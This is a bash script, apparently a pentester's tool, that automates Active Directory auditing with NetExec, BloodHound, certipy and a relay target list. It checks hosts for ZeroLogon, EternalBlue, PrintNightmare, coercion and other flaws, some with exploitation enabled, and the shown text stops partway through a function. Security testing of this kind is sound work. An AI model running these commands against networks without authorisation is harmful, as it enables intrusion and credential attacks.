#!/bin/bash


if [ $# -ne 6 ] # Check for given arguments
then
	echo -e "You need to specify the domain, DC hostname, DC ip, user, password between simple quotes and auth protocol (NTLM/KERBEROS).\n"
	echo -e "Usage:"
	echo -e "\t$0 <domain.local> <dc_hostname> <dc_ip> <user> '<password>' <auth_protocol>"
	exit 1
	
elif [ "$6" != "NTLM" ] && [ "$6" != "KERBEROS" ] # Check Auth Protocol
then
	echo -e "Wrong authentication protocol specified, it needs to be NTLM or KERBEROS"
	exit 1
else
	domain=$1
	dc_hostname=$2
	dc_ip=$3
	user=$4
	password=$5
	auth_protocol=$6
	base_dn=$(echo -e "$domain" | sed -E 's/([^.]+)(\.|$)/DC=\U\1\E,/g;s/,$//') # Transform domain.local to DC=DOMAIN,DC=LOCAL
fi



# COLORS

NOCOLOR='\033[0m'
RED='\033[1;31m'
GREEN='\033[1;32m'
CYAN='\033[1;36m'
YELLOW='\033[1;33m'
PURPLE='\033[1;35m'


# FUNCTIONS

function result {
	if [ ${PIPESTATUS[0]} -eq 0 ]
	then
		echo -e "\n$GREEN[+] Command successful $NOCOLOR"
		return 0
	else
		echo -e "\n$RED[-] Command failed, status code : ${PIPESTATUS[0]}"
		return 1
	fi
}

LOG_DIR="logs"
LOG_FILE="$LOG_DIR/enumAD.log"
SCREEN_DIR="screenshots"
RESULTS="enumAD.results"

ldap_hosts=hosts/ldap_hosts
smb_hosts=hosts/smb_hosts

# Fonction de logging
function log {
    local DATE=$(date '+%Y-%m-%d %H:%M:%S')
    echo "[$DATE] $1" | tee -a "$LOG_FILE"
}

function GEN_HOSTS {
	echo -e "\n$CYAN--Ajout des hotes au fichier /etc/hosts...$NOCOLOR\n" | tee -a "$LOG_FILE"
	#ERROR=$(nxc smb $smb_hosts -d "$domain" -u "$user" -p "$password" -k | grep -o 'Connection error')
	#if [[ -n "$ERROR" ]]
	#then
		#echo -e "$YELLOW[-] Problème de resolution de nom -> $NOCOLOR nxc smb $smb_hosts -d "$domain" -u "$user" -p "$password" -k | grep 'Connection error'"
		#echo -e "$GREEN[i] Ajout des hotes au fichier /etc/hosts"
		nxc smb $smb_hosts --generate-hosts-file hosts_file
		HOSTS=$(echo -e "\n#$domain" | sudo tee -a /etc/hosts && cat hosts_file | sudo tee -a /etc/hosts)
		echo -e "$GREEN[+] Hotes ajoutés au fichier /etc/hosts"
		rm hosts_file
	#else
		#echo -e "\n$GREEN[+] Name resolution is OK...$NOCOLOR\n" | tee -a "$LOG_FILE"
	#fi
}

function SCREENSHOT {
	local IN_FILE=$1
	local OUT_FILE=$2
	local ORIGINAL_CMD=$3
	local SCREENSHOT_CMD=$4
	TIMESTAMP=$(date '+%Y%m%d_%H%M%S')
    	SCREENSHOT="$SCREEN_DIR/"$OUT_FILE"_${domain}_${TIMESTAMP}.png"
    	termshot -C 117 -p 15 -m 20 --no-shadow --no-decoration --filename "$SCREENSHOT" -- "printf '\033[1;36m$ %s\033[0m''$ORIGINAL_CMD\n' & $SCREENSHOT_CMD"
    	if result
	then
		echo -e "$GREEN[+] Screenshot saved in $SCREENSHOT$NOCOLOR\n"
	else
		echo -e "$RED[-] Screenshot failed$NOCOLOR\n"
	fi
}


# Fonction pour vérifier que les modules sont bien passés sur tous les hôtes SMB
function CHECK_COUNT_SMB {
	local check=$1
	nb_hosts=$(cat $smb_hosts | wc -l)
	nb_check=$(cat $check | grep -Eo '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort -u | wc -l)
	
	if [[ "$nb_check" < "$nb_hosts" ]]
	then
		hosts=$(cat $smb_hosts | sort -u)
		hosts_checked=$(cat $check | grep -Eo '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort -u)
		diff=$(comm -3 <(printf '%s\n' "$hosts") <(printf '%s\n' "$hosts_checked"))
		echo -e "$RED[!] Le check n'est pas passé sur les hotes :\n$diff"
	else
		echo -e "$GREEN[+] Le check est passé sur tous les hotes$NOCOLOR"
	fi
}

function CHECK_SCAN_OK {
	# Check si pas de timeout
	CHECK_TIMEOUT=$(cat $TMP_FILE | grep "host timed out" | grep -Eo '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort -u)
	if [[ -n $CHECK_TIMEOUT ]]
	then
		echo -e "$RED[!] Un timeout est survenu sur les ip :\n$CHECK_TIMEOUT$NOCOLOR"
		return 1
	else
		# Check si le module est bien passé sur tous les hôtes
		local PROTO=$1
		if [[ "$PROTO" == "SMB" ]]
		then
			NB_SMB_HOSTS=$(cat $smb_hosts | wc -l)
			CHECK_NB_SCANNED_HOSTS=$(cat $TMP_FILE | grep -Eoa '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort -u | wc -l)
			if [[ "$CHECK_NB_SCANNED_HOSTS" < "$NB_SMB_HOSTS" ]]
			then
				hosts=$(cat $smb_hosts | sort -u)
				hosts_checked=$(cat $TMP_FILE | grep -Eoa '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort -u)
				diff=$(comm -3 <(printf '%s\n' "$hosts") <(printf '%s\n' "$hosts_checked"))
				echo -e "$RED[!] Le check n'est pas passé sur les hotes :\n$diff$NOCOLOR"
				return 1
			else
				echo -e "$GREEN[+] Le check est passé sur tous les hotes$NOCOLOR"
				return 0
			fi
		elif [[ "$PROTO" == "LDAP" ]]
		then
			NB_LDAP_HOSTS=$(cat $ldap_hosts | wc -l)
			CHECK_NB_SCANNED_HOSTS=$(cat $TMP_FILE | grep -Eoa '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort -u | wc -l)
			if [[ "$CHECK_NB_SCANNED_HOSTS" < "$NB_LDAP_HOSTS" ]]
			then
				hosts=$(cat $ldap_hosts | sort -u)
				hosts_checked=$(cat $TMP_FILE | grep -Eoa '([0-9]{1,3}\.){3}[0-9]{1,3}' | sort -u)
				diff=$(comm -3 <(printf '%s\n' "$hosts") <(printf '%s\n' "$hosts_checked"))
				echo -e "$RED[!] Le check n'est pas passé sur les hotes :\n$diff$NOCOLOR"
				return 1
			else
				echo -e "$GREEN[+] Le check est passé sur tous les hotes$NOCOLOR"
				return 0
			fi
		else
			echo -e "$RED[!] Protocol SMB/LDAP non indiqué, le check scan n'est pas passé...$NOCOLOR"
		fi
	fi	
}

# Fonction pour repasser les checks en cas d'echec de scan
function RUN_SCAN_RETRY {

    local PROTO="$1"
    local CMD="$2"
    local MAX_RETRIES=3
    local ATTEMPT=1
    TMP_FILE=.tmp/check

    while true; do

        # Nettoyage des anciens résultats
        > "$TMP_FILE"

        # Exécution du scan
        script -e -q -c "$CMD" -O $TMP_FILE

        # Vérification
        if CHECK_SCAN_OK "$PROTO"
        then
            return 0
        fi

        if [[ "$ATTEMPT" -ge "$MAX_RETRIES" ]]
        then
            echo -e "$RED[!] Nombre maximum de tentatives atteint. Le scan n'est pas passé sur tous les hotes. Relancer $CMD manuellement sur les hôtes $diff.$NOCOLOR" | tee -a "$LOG_FILE"
            return 0 # return 0 quand même car sinon les checks se font pas et flemme de tout réecrire. (oui je sais...)
        fi

        echo -e "$YELLOW[!] Relance du scan ($ATTEMPT/$MAX_RETRIES) dans 2 secondes...$NOCOLOR"

        sleep 2
        ((ATTEMPT++))
    done
}

function makedirs {
	DIRS=(
    "scans"
    "hosts"
    "nmap"
    "relay"
    "shares"
    "AD/DNS_records"
    "AD/ADCS"
    "screenshots"
    "$LOG_DIR"
    ".tmp"
	)
	"\n$CYAN--Creating directories...$NOCOLOR\n" | tee -a "$LOG_FILE"
	for DIR in "${DIRS[@]}"
	do
    	if [ ! -d "$DIR" ]
    	then
        	mkdir -p "$DIR"
        	echo -e "$GREEN[+] Directory $DIR created$NOCOLOR\n"
    	else
        	echo -e "$RED[=] Directory $DIR already exists$NOCOLOR\n"
    	fi
	done
}

function clock_sync {
	echo -e "\n$CYAN--Synchronising clock with the DC...$NOCOLOR\n" | tee -a "$LOG_FILE"
	sudo ntpdate $dc_ip
	result
}

function get_TGT {
	echo -e "\n$CYAN--Requesting kerberos ticket for $user...$NOCOLOR\n" | tee -a "$LOG_FILE"
	getTGT.py $domain/$user:$password -dc-ip $dc_hostname
	export KRB5CCNAME=$user.ccache
	result
}

function cve_check {
	if [ $auth_protocol == "KERBEROS" ]
	then
		CMDs_smb=("nxc smb $smb_hosts -d $domain -u $user -p $password -k -M ms17-010" "nxc smb $smb_hosts -d $domain -u $user -p $password -k -M coerce_plus" "nxc smb $smb_hosts -d $domain -u $user -p $password -k -M printnightmare" "nxc smb $smb_hosts -d $domain -u $user -p $password -k -M smbghost" "nxc smb $smb_hosts -d $domain -u $user -p $password -k -M enum_cve -o CVE=CVE-2025-33073 EXPLOITATION=True" "nxc smb $ldap_hosts -d $domain -u $user -p $password -k -M enum_cve -o CVE=KB5126646 EXPLOITATION=True" "nxc smb $smb_hosts -d $domain -u $user -p $password -k -M remove-mic")
		CMDs_ldap=("nxc smb $ldap_hosts -d $domain -u $user -p $password -k -M zerologon" "nxc smb $ldap_hosts -d $domain -u $user -p $password -k -M nopac" "nxc ldap $ldap_hosts -d $domain -u $user -p $password -k -M badsuccessor")
	else
		CMDs_smb=("nxc smb $smb_hosts -u '' -p '' -M ms17-010" "nxc smb $smb_hosts -u '' -p '' -M coerce_plus" "nxc smb $smb_hosts -d $domain -u $user -p $password -M printnightmare" "nxc smb $smb_hosts -d $domain -u $user -p $password -M smbghost" "nxc smb $smb_hosts -d $domain -u $user -p $password -M enum_cve -o CVE=CVE-2025-33073 EXPLOITATION=True" "nxc smb $ldap_hosts -d $domain -u $user -p $password -M enum_cve -o CVE=KB5126646 EXPLOITATION=True" "nxc smb $smb_hosts -d $domain -u $user -p $password -M remove-mic")
		CMDs_ldap=("nxc smb $ldap_hosts -u '' -p '' -M zerologon" "nxc smb $ldap_hosts -d $domain -u $user -p $password -M nopac" "nxc ldap $ldap_hosts -d $domain -u $user -p $password -M badsuccessor")
	fi
	
	for CMD in "${CMDs_ldap[@]}"
	do
		if [[ "$CMD" == *"zerologon"* ]]
		then
			echo -e "\n$CYAN--Checking if DCs are vulnerable to ZeroLogon...$NOCOLOR\n" | tee -a "$LOG_FILE"
		elif [[ "$CMD" == *"nopac"* ]]
		then
			echo -e "\n$CYAN--Checking if DCs are vulnerable to NoPAC...$NOCOLOR\n" | tee -a "$LOG_FILE"
		elif [[ "$CMD" == *"badsuccessor"* ]]
		then
			echo -e "\n$CYAN--Checking if DCs are vulnerable to badsuccessor...$NOCOLOR\n" | tee -a "$LOG_FILE"
		fi
		
		if RUN_SCAN_RETRY LDAP "$CMD"
		then
			CHECK_CMD="cat $TMP_FILE | grep -i \"vulnerable\""
			SCREENSHOT_CMD="$CHECK_CMD"
			VULN=$(eval $CHECK_CMD)
			if [[ -z "$VULN" ]]
			then
				if [[ "$CMD" == *"zerologon"* ]]
				then
					echo -e "$GREEN[OK] DCs non vulnerables à ZeroLogon$NOCOLOR" | tee -a "$RESULTS"
				elif [[ "$CMD" == *"nopac"* ]]
				then
					echo -e "$GREEN[OK] DCs non vulnerables à NoPAC$NOCOLOR" | tee -a "$RESULTS"
				elif [[ "$CMD" == *"badsuccessor"* ]]
				then
					echo -e "$GREEN[OK] DCs non vulnerables à badsuccessor$NOCOLOR" | tee -a "$RESULTS"
				fi
			else
				if [[ "$CMD" == *"zerologon"* ]]
				then
					OUT_FILE=scans/vulnerable_zerologon
					NOM_VULN="DC vulnerable à ZeroLogon"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] ZeroLogon checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				elif [[ "$CMD" == *"nopac"* ]]
				then
					OUT_FILE=scans/vulnerable_nopac
					NOM_VULN="DC vulnerable à NoPAC"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] NoPAC checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				elif [[ "$CMD" == *"badsuccessor"* ]]
				then
					OUT_FILE=scans/vulnerable_badsuccessor
					NOM_VULN="DC vulnerable à BadSuccessor"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] BadSuccessor checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				fi
			fi
		else
			echo -e "$YELLOW[!] ERREUR DANS L'identification de la CVE" | tee -a "$LOG_FILE"
		fi
	done

	for CMD in "${CMDs_smb[@]}"
	do
		if [[ "$CMD" == *"ms17-010"* ]]
		then
			echo -e "\n$CYAN--Checking if computers are vulnerable to Eternalblue...$NOCOLOR\n" | tee -a "$LOG_FILE"
		elif [[ "$CMD" == *"coerce_plus"* ]]
		then
			echo -e "\n$CYAN--Checking if computers are vulnerable to coercions techniques...$NOCOLOR\n" | tee -a "$LOG_FILE"
		elif [[ "$CMD" == *"printnightmare"* ]]
		then
			echo -e "\n$CYAN--Checking if computers are vulnerable to PrintNightmare...$NOCOLOR\n" | tee -a "$LOG_FILE"
		elif [[ "$CMD" == *"smbghost"* ]]
		then
			echo -e "\n$CYAN--Checking if computers are vulnerable to SMBGhost...$NOCOLOR\n" | tee -a "$LOG_FILE"
		elif [[ "$CMD" == *"CVE-2025-33073"* ]]
		then
			echo -e "\n$CYAN--Checking if computers are vulnerable to NTLM Reflection...$NOCOLOR\n" | tee -a "$LOG_FILE"
		elif [[ "$CMD" == *"KB5126646"* ]]
		then
			echo -e "\n$CYAN--Checking if DCs are vulnerable to LDAP signing bypass...$NOCOLOR\n" | tee -a "$LOG_FILE"
		elif [[ "$CMD" == *"CVE-2025-58726"* ]]
		then
			echo -e "\n$CYAN--Checking if computers are vulnerable to Ghost SPNs...$NOCOLOR\n" | tee -a "$LOG_FILE"
		elif [[ "$CMD" == *"remove-mic"* ]]
		then
			echo -e "\n$CYAN--Checking if computers are vulnerable to Remove MIC...$NOCOLOR\n" | tee -a "$LOG_FILE"
		fi
		
		if RUN_SCAN_RETRY SMB "$CMD"
		then
			CHECK_CMD="cat $TMP_FILE | grep -iE \"vulnerable|NTLM reflection|LDAP Signing Bypass|Ghost SPN\" | grep -vE \"does NOT appear vulnerable|is not vulnerable\""
			SCREENSHOT_CMD="$CHECK_CMD"
			VULN=$(eval $CHECK_CMD)
			if [[ -z "$VULN" ]]
			then
				if [[ "$CMD" == *"ms17-010"* ]]
				then
					echo -e "$GREEN[OK] Machines non vulnerables à EternalBlue$NOCOLOR" | tee -a "$RESULTS"
				elif [[ "$CMD" == *"coerce_plus"* ]]
				then
					echo -e "$GREEN[OK] Machines non vulnerables aux attaques de coercition$NOCOLOR" | tee -a "$RESULTS"
				elif [[ "$CMD" == *"printnightmare"* ]]
				then
					echo -e "$GREEN[OK] Machines non vulnerables à PrintNightmare$NOCOLOR" | tee -a "$RESULTS"
				elif [[ "$CMD" == *"smbghost"* ]]
				then
					echo -e "$GREEN[OK] Machines non vulnerables à SmbGhost$NOCOLOR" | tee -a "$RESULTS"
				elif [[ "$CMD" == *"CVE-2025-33073"* ]]
				then
					echo -e "$GREEN[OK] Machines non vulnerables à la reflection NTLM$NOCOLOR" | tee -a "$RESULTS"
				elif [[ "$CMD" == *"KB5126646"* ]]
				then
					echo -e "$GREEN[OK] DCs non vulnerables au contournement de la signature LDAP$NOCOLOR" | tee -a "$RESULTS"
				#Ghost SPN elif [[ "$CMD" == *"KB5126646"* ]]
				#then
				#	echo -e "$GREEN[OK] DCs non vulnerables aux $NOCOLOR" | tee -a "$RESULTS"
				elif [[ "$CMD" == *"remove-mic"* ]]
				then
					echo -e "$GREEN[OK] Machines non vulnerables à Remove MIC$NOCOLOR" | tee -a "$RESULTS"	
				fi
			else
				if [[ "$CMD" == *"ms17-010"* ]]
				then
					OUT_FILE=scans/vulnerable_eternalblue
					NOM_VULN="Machines vulnerables à Eternalblue"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] Eternalblue checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				elif [[ "$CMD" == *"coerce_plus"* ]]
				then
					OUT_FILE=scans/vulnerable_coercitions
					NOM_VULN="Machines vulnerables à la coercition"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] Coercions checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				elif [[ "$CMD" == *"printnightmare"* ]]
				then
					OUT_FILE=scans/vulnerable_printnightmare
					NOM_VULN="Machines vulnerables à PrintNightmare"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] PrintNightmare checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				elif [[ "$CMD" == *"smbghost"* ]]
				then
					OUT_FILE=scans/vulnerable_smbghost
					NOM_VULN="Machines potentiellement vulnerables à SMBGhost"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] SMBGhost checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				elif [[ "$CMD" == *"CVE-2025-33073"* ]]
				then
					OUT_FILE=scans/vulnerable_ntlm_reflection
					NOM_VULN="Machines vulnerables à la reflection NTLM"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] NTLM Reflexion checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				elif [[ "$CMD" == *"KB5126646"* ]]
				then
					OUT_FILE=scans/vulnerable_ldap_signing_bypass
					NOM_VULN="DCs vulnerables au contournement de la signature LDAP"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] LDAP signing bypass checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				elif [[ "$CMD" == *"CVE-2025-58726"* ]]
				then
					OUT_FILE=scans/vulnerable_ldap_signing_bypass
					NOM_VULN="Machines vulnerables a Ghost SPN"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] LDAP signing bypass checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
				elif [[ "$CMD" == *"remove-mic"* ]]
				then
					OUT_FILE=scans/vulnerable_remove-mic
					NOM_VULN="Machines vulnerables à Remove MIC"
    					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    					eval "$CHECK_CMD" > "$OUT_FILE"
    					SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
					echo -e "$GREEN[+] Remove MIC checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"	
				fi
			fi
		else
			echo -e "$YELLOW[!] ERREUR DANS L'identification de la CVE" | tee -a "$LOG_FILE"
		fi
	done
}

function collect_Bloodhound_data {
	echo -e "\n$CYAN--Running Sharphound data collection...$NOCOLOR\n"	
	if [ $auth_protocol == "KERBEROS" ]
	then
		bloodhound-ce-python -c All,LoggedOn --zip -d "$domain" -u "$user" -p "$password" -k -ns $dc_ip && mv *_bloodhound.zip AD/
	else
		bloodhound-ce-python -c All,LoggedOn --zip -d "$domain" -u "$user" -p "$password" -ns $dc_ip && mv *_bloodhound.zip AD/ 
	fi
	result
}

function get_LDAP_domains {
	echo -e "\n$CYAN--Extracting LDAP domains...$NOCOLOR\n" | tee -a "$LOG_FILE"
	nxc ldap $ldap_hosts | grep -oP '(?<=domain:)[^)]+' | tee -a AD/domains.lst
	result
	echo -e "$GREEN LDAP domains extracted in AD/domains.lst $NOCOLOR"
}

function ADCS_check {
	echo -e "\n$CYAN--Checking ADCS...$NOCOLOR\n" | tee -a "$LOG_FILE"
	nxc smb $ldap_hosts -M enum_ca | grep ENUM_CA | tee -a AD/ADCS/CA
	if [ $auth_protocol == "KERBEROS" ]
	then
		nxc ldap $ldap_hosts -d $domain -u $user -p $password -k -M adcs | grep ADCS | tee -a AD/ADCS/CA
		certipy-ad find -enabled -u $user@$domain -p $password -k -dc-ip $dc_ip -json -output ADCS_"$domain"_certipy && mv ADCS_"$domain"_certipy*.json AD/ADCS
	else
		nxc ldap $ldap_hosts -d $domain -u $user -p $password -M adcs | grep ADCS | tee -a AD/ADCS/CA
		certipy-ad find -enabled -u $user@$domain -p $password -dc-ip $dc_ip -json -output ADCS_"$domain"_certipy && mv ADCS_"$domain"_certipy*.json AD/ADCS
	fi
	grep -i "ESC" AD/ADCS/ADCS_"$domain"_certipy_*.json | tee -a AD/ADCS/ESCs_$domain.lst
	result
	echo -e "$GREEN ADCS checked and data collected in AD/ADCS $NOCOLOR"
}

function LDAP_signing {
	echo -e "\n$CYAN--Checking if LDAP requires Signing and LDAPS channel binding...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE_LDAP=scans/no_ldap_signing
	OUT_FILE_LDAPS=scans/no_ldaps_channel_binding
	CMD="nxc ldap $ldap_hosts"
	if RUN_SCAN_RETRY LDAP "$CMD"
	then
		CHECK_CMD_LDAP="cat $TMP_FILE | grep \"signing:None\""
		CHECK_CMD_LDAPS="cat $TMP_FILE | grep \"channel binding:Never\""
		VULN_LDAP=$(eval $CHECK_CMD_LDAP)
		VULN_LDAPS=$(eval $CHECK_CMD_LDAPS)
		SCREENSHOT_CMD="cat $TMP_FILE | grep \"signing:\""
		if [[ -z "$VULN_LDAP" && -z "$VULN_LDAPS" ]]
		then
			echo -e "$GREEN[OK] Signature LDAP requise et channel binding activé sur LDAPS$NOCOLOR" | tee -a "$RESULTS"
		else
			if [[ -n "$VULN_LDAP" ]]
			then
				NOM_VULN="Signature LDAP non requise"
				echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    				eval "$CHECK_CMD_LDAP" > "$OUT_FILE_LDAP"
    				SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
				echo -e "$GREEN[+] LDAP Signing checked and collected in $OUT_FILE_LDAP$NOCOLOR" | tee -a "$LOG_FILE"
			else
				echo -e "$YELLOW[!] La signature LDAP n'a pas pu être vérifiée" | tee -a "$LOG_FILE"
			fi
			
			if [[ -n "$VULN_LDAPS" ]]
			then
				NOM_VULN="Channel Binding non requis sur LDAPS"
  	  			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    				eval "$CHECK_CMD_LDAPS" > "$OUT_FILE_LDAPS"
    				SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
				echo -e "$GREEN[+] LDAPS channel binding checked and collected in $OUT_FILE_LDAPS$NOCOLOR" | tee -a "$LOG_FILE"
			else
				echo -e "$YELLOW[!] Le Channel Binding sur LDAPS n'a pas pu être vérifié" | tee -a "$LOG_FILE"
			fi
		fi
	fi
}

function SMB_checks {
	echo -e "\n$CYAN--Checking if SMB requires Signing...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE=scans/no_smb_signing
	CMD="nxc smb $smb_hosts"
	if RUN_SCAN_RETRY SMB "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep \"signing:False\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Pas de signature non requise sur SMB$NOCOLOR" | tee -a "$RESULTS"
		else
			NOM_VULN="Signature SMB non requise"
    			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    			eval "$CHECK_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
    			GEN_LIST=$(nxc smb $smb_hosts --gen-relay-list relay/no_smb_signing_hosts)
			echo -e "$GREEN[+] SMB signing checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
		
		echo -e "\n$CYAN--Checking if SMBv1 is enabled...$NOCOLOR\n" | tee -a "$LOG_FILE"
		OUT_FILE=scans/SMBv1_hosts
		CHECK_CMD="cat $TMP_FILE | grep \"SMBv1:True\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Pas d'SMBv1$NOCOLOR" | tee -a "$RESULTS"
		else
			NOM_VULN="Protocol SMBv1 utilisé"
    			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    			eval "$CHECK_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] SMBv1 checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
	else
		echo -e "$YELLOW[!] La signature SMB et l'utilisation d'SMBv1 n'ont pas pu être vérifiées" | tee -a "$LOG_FILE"
	fi
	
	
}

function get_WebClient_enabled {
	echo -e "\n$CYAN--Checking if WebClient is enabled on computers...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE=scans/webclient_enabled
	if [ $auth_protocol == "KERBEROS" ]
	then
		CMD="nxc smb $smb_hosts -d "$domain" -u "$user" -p "$password" -k -M webdav"
	else
		CMD="nxc smb $smb_hosts -d "$domain" -u "$user" -p "$password" -M webdav"
	fi
	if RUN_SCAN_RETRY SMB "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep \"WebClient Service enabled\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Pas de services WebClient$NOCOLOR" | tee -a "$RESULTS"
		else
			NOM_VULN="Services WebClient activés"
    			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    			eval "$CHECK_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] WebClient checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
	else
		echo -e "$YELLOW[!] ERREUR DANS L'identification des services WebClient" | tee -a "$LOG_FILE"
	fi
	
}

function get_spooler_enabled {
	echo -e "\n$CYAN--Checking if spooler is enabled on computers...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE=scans/spooler_enabled
	if [ $auth_protocol == "KERBEROS" ]
	then
		CMD="nxc smb $smb_hosts -d "$domain" -u "$user" -p "$password" -k -M spooler"
	else
		CMD="nxc smb $smb_hosts -d "$domain" -u "$user" -p "$password" -M spooler"
	fi
	if RUN_SCAN_RETRY SMB "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep \"Spooler service enabled\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Pas de services PrintSpooler$NOCOLOR" | tee -a "$RESULTS"
		else
			NOM_VULN="Services Spooler actifs"
    			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    			eval "$CHECK_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] PrintSpooler checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
	else
		echo -e "$YELLOW[!] ERREUR DANS L'identification des services PrintSpooler" | tee -a "$LOG_FILE"
	fi
}

function get_AD_users {
	echo -e "\n$CYAN--Collecting users...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
	for DC in $(cat $ldap_hosts)
	do
		nxc ldap $DC -d $domain -u $user -p $password -k --users | awk '{print $5}' | grep -vE '[*]|[+]|krbtgt|-Username-' | tee AD/DC_"$DC"_users
	done
	else
	for DC in $(cat $ldap_hosts)
	do
